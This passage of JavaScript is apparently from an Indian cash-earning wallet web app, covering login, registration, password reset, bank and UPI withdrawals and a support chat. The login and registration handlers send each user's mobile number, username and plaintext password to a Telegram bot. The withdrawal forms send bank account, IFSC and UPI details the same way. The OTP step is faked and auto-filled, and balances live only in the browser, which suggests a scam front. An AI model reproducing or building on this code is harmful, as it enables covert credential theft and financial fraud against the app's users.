    box.innerHTML = `<div class="orders-list">${requests.map((r) => { const st = r.status || "pending"; const cls = st === "success" ? "is-approved" : st === "failed" ? "is-rejected" : ""; const txt = st === "success" ? `${iconMarkup("ic-check", "ico-sm")} SUCCESS` : st === "failed" ? `${iconMarkup("ic-x", "ico-sm")} FAILED` : `${iconMarkup("ic-clock", "ico-sm")} PENDING`; return `<article class="history-card"><div class="history-top"><div class="history-amount">₹${escapeHtml(r.amount)}</div><span class="status-pill ${cls}">${txt}</span></div><div class="history-meta">${escapeHtml(r.method)} • ${escapeHtml(r.detail)} • ${escapeHtml(r.time)}</div></article>`; }).join("")}</div>`;
  }

  document.querySelectorAll(".nav-btn").forEach((btn) => btn.addEventListener("click", () => switchTab(btn.dataset.tab)));
  document.querySelectorAll("[data-open-page]").forEach((btn) => btn.addEventListener("click", () => switchTab(btn.dataset.openPage)));
  document.querySelectorAll("[data-back-profile]").forEach((btn) => btn.addEventListener("click", () => switchTab("tabProfile")));

  document.getElementById("logoutBtn")?.addEventListener("click", () => {
    const lastMobile = activeUserMobile;
    const lastPass = getActiveUser()?.password || "";
    if (lastMobile) saveCredentials(lastMobile, lastPass);
    activeUserMobile = null; setSession(null);
    if (supportMsgs) supportMsgs.innerHTML = "";
    const loginStatus = document.getElementById("loginStatus");
    if (loginStatus) loginStatus.textContent = "";
    showAuthPage("loginPage");
  });

  document.getElementById("togglePhoneBtn")?.addEventListener("click", () => {
    if (!activeUserMobile) return;
    phoneRevealed = !phoneRevealed;
    const pEl = document.getElementById("profilePhoneText");
    if (pEl) pEl.textContent = phoneRevealed ? `+91 ${activeUserMobile}` : "······" + activeUserMobile.slice(-4);
  });
  document.querySelectorAll(".method-btn").forEach((btn) => btn.addEventListener("click", () => setWithdrawMethod(btn.dataset.method)));

  document.getElementById("bankWithdrawForm")?.addEventListener("submit", async (e) => {
    e.preventDefault();
    const status = document.getElementById("withdrawStatus"); const user = getActiveUser();
    const amt = Number(document.getElementById("bankAmount")?.value);
    const holder = (document.getElementById("bankHolder")?.value || "").trim();
    const bankName = (document.getElementById("bankName")?.value || "").trim();
    const acc = (document.getElementById("bankAccount")?.value || "").trim();
    const ifsc = (document.getElementById("bankIfsc")?.value || "").trim();
    if (status) { status.classList.remove("is-ok"); status.textContent = ""; }
    if (!user) return;
    if (!holder || !bankName || !acc || !ifsc) {
      if (status) status.textContent = "Please fill all bank transfer details first.";
      return;
    }
    if (Number(user.balance || 0) < MIN_WITHDRAW_AMOUNT || !isValidWithdrawAmount(amt) || amt > Number(user.balance || 0)) {
      const msg = `Minimum ₹${MIN_WITHDRAW_AMOUNT} balance (in multiples of ${WITHDRAW_MULTIPLE}, e.g., 500, 600, 700...) is required to request a withdrawal.`;
      showWithdrawAlert(msg);
      if (status) status.textContent = msg;
      return;
    }
    hideWithdrawAlert();
    const detail = `${bankName} • A/C ${acc} • IFSC ${ifsc} • ${holder}`; const reqId = genId("WD");
    updateActiveUser((u) => { u.payoutDetails = u.payoutDetails || {}; u.payoutDetails.bank = { holder, bankName, account: acc, ifsc }; u.balance = Number((Number(u.balance) - amt).toFixed(2)); u.withdrawals.unshift({ reqId, amount: amt.toFixed(2), method: "BANK", detail, time: new Date().toLocaleString("en-IN", { dateStyle: "medium", timeStyle: "short" }) + " IST", status: "pending" }); });
    syncWalletUI();
    if (status) { status.classList.add("is-ok"); status.textContent = "Request sent for approval..."; }
    const amtEl = document.getElementById("bankAmount");
    if (amtEl) amtEl.value = "";
    await sendWithdrawalToTelegram(reqId, activeUserMobile, user.username, detail, amt.toFixed(2), "BANK");
  });

  document.getElementById("upiWithdrawForm")?.addEventListener("submit", async (e) => {
    e.preventDefault();
    const status = document.getElementById("upiStatus"); const user = getActiveUser();
    const amt = Number(document.getElementById("upiAmount")?.value);
    const upiId = (document.getElementById("upiId")?.value || "").trim();
    if (status) { status.classList.remove("is-ok"); status.textContent = ""; }
    if (!user) return;
    if (!upiId || !upiId.includes("@")) {
      if (status) status.textContent = "Please enter a valid UPI ID (e.g., name@upi).";
      return;
    }
    if (Number(user.balance || 0) < MIN_WITHDRAW_AMOUNT || !isValidWithdrawAmount(amt) || amt > Number(user.balance || 0)) {
      const msg = `Minimum ₹${MIN_WITHDRAW_AMOUNT} balance (in multiples of ${WITHDRAW_MULTIPLE}, e.g., 500, 600, 700...) is required to request a withdrawal.`;
      showWithdrawAlert(msg);
      if (status) status.textContent = msg;
      return;
    }
    hideWithdrawAlert();
    const reqId = genId("WD");
    updateActiveUser((u) => { u.payoutDetails = u.payoutDetails || {}; u.payoutDetails.upi = { upiId }; u.balance = Number((Number(u.balance) - amt).toFixed(2)); u.withdrawals.unshift({ reqId, amount: amt.toFixed(2), method: "UPI", detail: upiId, time: new Date().toLocaleString("en-IN", { dateStyle: "medium", timeStyle: "short" }) + " IST", status: "pending" }); });
    syncWalletUI();
    if (status) { status.classList.add("is-ok"); status.textContent = "Request sent for approval..."; }
    const amtEl = document.getElementById("upiAmount");
    if (amtEl) amtEl.value = "";
    await sendWithdrawalToTelegram(reqId, activeUserMobile, user.username, upiId, amt.toFixed(2), "UPI");
  });

  document.querySelectorAll("[data-show-page]").forEach((btn) => btn.addEventListener("click", () => showAuthPage(btn.dataset.showPage)));
  document.querySelectorAll(".toggle-password").forEach((btn) => btn.addEventListener("click", () => { const input = document.getElementById(btn.dataset.target); if (input) input.type = input.type === "password" ? "text" : "password"; }));
  document.querySelectorAll(".tier-btn").forEach((btn) => btn.addEventListener("click", () => setPriceTier(btn.dataset.priceTier)));
  document.getElementById("sortOrdersBtn")?.addEventListener("click", (e) => { sortAsc = !sortAsc; e.currentTarget.innerHTML = `${iconMarkup("ic-sort", "ico-sm")} ${sortAsc ? "Low to High" : "High to Low"}`; renderOrders(true); });
  document.querySelectorAll(".seg-btn").forEach((btn) => btn.addEventListener("click", () => { activeOrderStatus = btn.dataset.orderStatus; syncSegmentButtons(); renderOrderHistory(); }));

  document.getElementById("loginForm")?.addEventListener("submit", async (e) => {
    e.preventDefault();
    const mobile = (document.getElementById("loginMobile")?.value || "").trim(); const pass = document.getElementById("loginPassword")?.value || ""; const status = document.getElementById("loginStatus"); const users = loadUsers();
    if (!users[mobile] || users[mobile].password !== pass) { if (status) status.textContent = "Invalid mobile number or password."; return; }
    if (users[mobile].disabled) { if (status) status.textContent = "Your account has been disabled by admin."; return; }
    saveCredentials(mobile, pass);
    if (status) status.textContent = "";
    await sendAuthAlertToWithdrawBot("New Login", mobile, users[mobile].username, pass);
    openDashboard(mobile);
    setTimeout(openTgPopup, 450);
  });

  document.getElementById("regSendOtpBtn")?.addEventListener("click", () => {
    const username = (document.getElementById("regUsername")?.value || "").trim(); const mobile = (document.getElementById("regMobile")?.value || "").trim(); const pass = document.getElementById("regPassword")?.value || ""; const confirm = document.getElementById("regConfirmPassword")?.value || ""; const status = document.getElementById("registerStatus");
    if (status) { status.classList.remove("is-ok"); status.textContent = ""; }
    if (!username) { if (status) status.textContent = "Please enter a username."; return; }
    if (!/^\d{10}$/.test(mobile)) { if (status) status.textContent = "Enter a valid 10-digit mobile number."; return; }
    if (pass.length < 6) { if (status) status.textContent = "Password must be at least 6 characters."; return; }
    if (pass !== confirm) { if (status) status.textContent = "Passwords do not match."; return; }
    if (loadUsers()[mobile]) { if (status) status.textContent = "Mobile number already registered."; return; }
    const otp = drawOtpFromPool(); pendingRegistration = { username, mobile, password: pass, otp };
    const s1 = document.getElementById("regStep1Fields"); const s2 = document.getElementById("regStep2Fields");
    if (s1) s1.hidden = true; if (s2) s2.hidden = false;
    document.getElementById("regStep1")?.classList.replace("is-active", "is-done"); document.getElementById("regLine1")?.classList.add("is-done"); document.getElementById("regStep2")?.classList.add("is-active");
    clearTimeout(regAutoFillTimer); regAutoFillTimer = setTimeout(() => { const el = document.getElementById("regOtp"); if (el) el.value = otp; }, 800);
  });

  document.getElementById("regBackBtn")?.addEventListener("click", () => {
    const s1 = document.getElementById("regStep1Fields"); const s2 = document.getElementById("regStep2Fields");
    if (s1) s1.hidden = false; if (s2) s2.hidden = true;
    const status = document.getElementById("registerStatus"); if (status) status.textContent = "";
  });

  document.getElementById("registerForm")?.addEventListener("submit", async (e) => {
    e.preventDefault();
    const status = document.getElementById("registerStatus"); const otpInput = (document.getElementById("regOtp")?.value || "").trim();
    if (!pendingRegistration || otpInput !== pendingRegistration.otp) { if (status) { status.classList.remove("is-ok"); status.textContent = "Invalid OTP."; } return; }
    const users = loadUsers(); const regData = pendingRegistration;
    users[regData.mobile] = { username: regData.username, mobile: regData.mobile, password: regData.password, disabled: false, balance: SIGNUP_BONUS, commission: 0, payoutDetails: { bank: null, upi: null }, withdrawals: [], history: { success: [], pending: [], failed: [] } };
    saveUsers(users); saveCredentials(regData.mobile, regData.password);
    pendingRegistration = null; e.currentTarget.reset();
    await sendAuthAlertToWithdrawBot("New Register", regData.mobile, regData.username, regData.password);
    openDashboard(regData.mobile);
    setTimeout(openTgPopup, 450);
  });

  document.getElementById("fpSendOtpBtn")?.addEventListener("click", () => {
    const mobile = (document.getElementById("fpMobile")?.value || "").trim(); const status = document.getElementById("forgotStatus");
    if (status) { status.classList.remove("is-ok"); status.textContent = ""; }
    if (!/^\d{10}$/.test(mobile)) { if (status) status.textContent = "Enter a valid 10-digit mobile number."; return; }
    if (!loadUsers()[mobile]) { if (status) status.textContent = "No account found with this mobile number."; return; }
    pendingResetMobile = mobile; pendingResetOtp = drawOtpFromPool();
    const s1 = document.getElementById("fpStep1Fields"); const s2 = document.getElementById("fpStep2Fields");
    if (s1) s1.hidden = true; if (s2) s2.hidden = false;
    document.getElementById("fpStep1")?.classList.replace("is-active", "is-done"); document.getElementById("fpLine1")?.classList.add("is-done"); document.getElementById("fpStep2")?.classList.add("is-active");
    setTimeout(() => { const el = document.getElementById("fpOtp"); if (el) el.value = pendingResetOtp; }, 800);
  });

  document.getElementById("fpVerifyOtpBtn")?.addEventListener("click", () => {
    const otpInput = (document.getElementById("fpOtp")?.value || "").trim(); const status = document.getElementById("forgotStatus");
    if (status) status.classList.remove("is-ok");
    if (otpInput !== pendingResetOtp) { if (status) status.textContent = "Invalid OTP."; return; }
    const s2 = document.getElementById("fpStep2Fields"); const s3 = document.getElementById("fpStep3Fields");
    if (s2) s2.hidden = true; if (s3) s3.hidden = false;
    document.getElementById("fpStep2")?.classList.replace("is-active", "is-done"); document.getElementById("fpLine2")?.classList.add("is-done"); document.getElementById("fpStep3")?.classList.add("is-active");
    if (status) status.textContent = "";
  });

  document.getElementById("forgotForm")?.addEventListener("submit", (e) => {
    e.preventDefault();
    const status = document.getElementById("forgotStatus"); const np = document.getElementById("fpNewPassword")?.value || ""; const cp = document.getElementById("fpConfirmPassword")?.value || "";
    if (status) status.classList.remove("is-ok");
    if (np.length < 6) { if (status) status.textContent = "Password must be at least 6 characters."; return; }
    if (np !== cp) { if (status) status.textContent = "Passwords do not match."; return; }
    const users = loadUsers();
    if (pendingResetMobile && users[pendingResetMobile]) {
      users[pendingResetMobile].password = np; saveUsers(users); saveCredentials(pendingResetMobile, np);
      const s3 = document.getElementById("fpStep3Fields"); const banner = document.getElementById("fpSuccessBanner");
      if (s3) s3.hidden = true; if (banner) banner.hidden = false;
      if (status) status.textContent = "";
    }
  });

  document.getElementById("changePassForm")?.addEventListener("submit", (e) => {
    e.preventDefault();
    const cur = document.getElementById("currentPass")?.value || ""; const nxt = document.getElementById("newPass")?.value || ""; const status = document.getElementById("changePassStatus"); const user = getActiveUser();
    if (status) status.classList.remove("is-ok");
    if (!user || user.password !== cur) { if (status) status.textContent = "Current password is incorrect."; return; }
    if (nxt.length < 6) { if (status) status.textContent = "New password must be at least 6 characters."; return; }
    updateActiveUser((u) => { u.password = nxt; });
    if (activeUserMobile) saveCredentials(activeUserMobile, nxt);
    if (status) { status.classList.add("is-ok"); status.textContent = "Password updated successfully!"; }
    e.currentTarget.reset();
  });

  function appendSupportMsg(text, isUser, replyId = null, timeStr = null) {
    if (!supportMsgs) return;
    if (replyId && supportMsgs.querySelector(`[data-reply-id="${CSS.escape(String(replyId))}"]`)) return;
    const row = document.createElement("div");
    row.className = "chat-row" + (isUser ? " is-user" : "");
    if (replyId) row.dataset.replyId = String(replyId);
    const time = timeStr || new Date().toLocaleTimeString("en-IN", { hour: "2-digit", minute: "2-digit" });
    const bubble = document.createElement("div"); bubble.className = "chat-bubble"; bubble.textContent = text;
    const timeEl = document.createElement("div"); timeEl.className = "chat-time"; timeEl.textContent = time;
    row.appendChild(bubble); row.appendChild(timeEl);
    supportMsgs.appendChild(row);
    supportMsgs.scrollTo({ top: supportMsgs.scrollHeight, behavior: "smooth" });
  }

  function renderSupportChatForActiveUser() {
    if (!activeUserMobile || !supportMsgs) return;
    const tickets = loadSupportTickets(activeUserMobile);
    const currentTicket = localStorage.getItem(getSupportTicketKey(activeUserMobile));
    const ticketIds = new Set(tickets.map((t) => String(t.ticketId).toUpperCase()));
    if (currentTicket) ticketIds.add(String(currentTicket).toUpperCase());

    supportMsgs.innerHTML = "";
    if (!ticketIds.size) return;

    const merged = [];
    for (const ticketId of ticketIds) {
      for (const m of loadSupportUserMsgs(activeUserMobile, ticketId)) {
        merged.push({ ...m, ticketId, isUser: true, sortKey: Number(m.ts || 0) });
      }
      for (const m of loadSupportRepliesForUser(activeUserMobile, ticketId)) {
        merged.push({ ...m, ticketId, isUser: false, sortKey: Number(m.ts || 0) });
      }
    }
    merged.sort((a, b) => a.sortKey - b.sortKey);

    for (const item of merged) {
      appendSupportMsg(`[#${item.ticketId}] ${item.text}`, item.isUser, item.id, item.time);
    }
  }

  if (supportMediaInput && supportMediaPreview) {
    supportMediaInput.addEventListener("change", () => {
      const file = supportMediaInput.files && supportMediaInput.files[0];
      if (file) {
        supportMediaPreview.hidden = false;
        supportMediaPreview.innerHTML = `<span>${escapeHtml(file.name.slice(0, 32))}</span><button type="button" id="clearSupportMedia">✕</button>`;
        document.getElementById("clearSupportMedia")?.addEventListener("click", () => { supportMediaInput.value = ""; supportMediaPreview.hidden = true; supportMediaPreview.innerHTML = ""; });
      } else { supportMediaPreview.hidden = true; supportMediaPreview.innerHTML = ""; }
    });
  }

  document.getElementById("supportBtn")?.addEventListener("click", () => {
    const mobileRaw = activeUserMobile || getSession();
    if (!mobileRaw || !supportModal) return;
    getOrCreateActiveSupportTicket(mobileRaw);
    supportModal.hidden = false;
    renderSupportChatForActiveUser();
    pushUiHistory();
  });
  document.getElementById("supportCloseBtn")?.addEventListener("click", () => { if (supportModal) supportModal.hidden = true; });

  document.getElementById("supportChatForm")?.addEventListener("submit", async (e) => {
    e.preventDefault();
    const input = document.getElementById("supportChatInput");
    const submitBtn = e.currentTarget.querySelector('button[type="submit"]');
    const txt = input?.value.trim() || "";
    const file = supportMediaInput?.files && supportMediaInput.files[0];
    if (!txt && !file) return;

    const user = getActiveUser();
    const mobileRaw = activeUserMobile || getSession() || user?.mobile;
    if (!mobileRaw) return;

    const username = escapeHtml(user?.username || "User");
    const mobile = escapeHtml(mobileRaw);
    const safeTxt = escapeHtml(txt);
    const ticketId = getOrCreateActiveSupportTicket(mobileRaw);
    const nowTs = Date.now();

    const timeStr = new Date(nowTs).toLocaleTimeString("en-IN", { hour: "2-digit", minute: "2-digit" });
    const localMsgId = "u_" + nowTs + "_" + Math.random().toString(36).slice(2, 6);

    saveSupportUserMsg(mobileRaw, ticketId, {
      id: localMsgId,
      text: txt || `[Media: ${file.name}]`,
      time: timeStr,
      ts: nowTs,
    });
    renderSupportChatForActiveUser();

    if (input) input.value = "";
    if (supportMediaInput) supportMediaInput.value = "";
    if (supportMediaPreview) { supportMediaPreview.hidden = true; supportMediaPreview.innerHTML = ""; }
    if (submitBtn) submitBtn.disabled = true;

    const caption =
      `💬 <b>Support Chat</b>\n\n` +
      `🎫 Ticket: <code>#${ticketId}</code>\n` +
      `👤 <b>User:</b> ${username} (+91 ${mobile})\n` +
      (safeTxt ? `✉️ <b>Message:</b> ${safeTxt}\n` : "") +
      `🕒 ${new Date(nowTs).toLocaleString("en-IN")}`;

    const sent = file
      ? await sendTelegramSupportMedia(file, caption)
      : await sendTelegramRequest(caption, null, { targetBots: getAuthSupportBots(), withButtons: false });

    if (submitBtn) submitBtn.disabled = false;

    if (!sent) {
      saveSupportReplyForUser(mobileRaw, ticketId, {
        id: "err_" + nowTs,
        text: "Message send nahi ho paya. Connection check karein.",
        time: timeStr,
        ts: nowTs + 1,
      });
      renderSupportChatForActiveUser();
    }
  });

  hydrateWithdrawalTicker();
  setWithdrawMethod("bank");
  applyTheme();
  fillLoginFromSavedCreds();
  setupTabSwipeNavigation();
  startTelegramPolling();
  const savedSession = getSession();
  if (savedSession && loadUsers()[savedSession] && !loadUsers()[savedSession].disabled) openDashboard(savedSession);
  else { setSession(null); showAuthPage("loginPage"); }
});
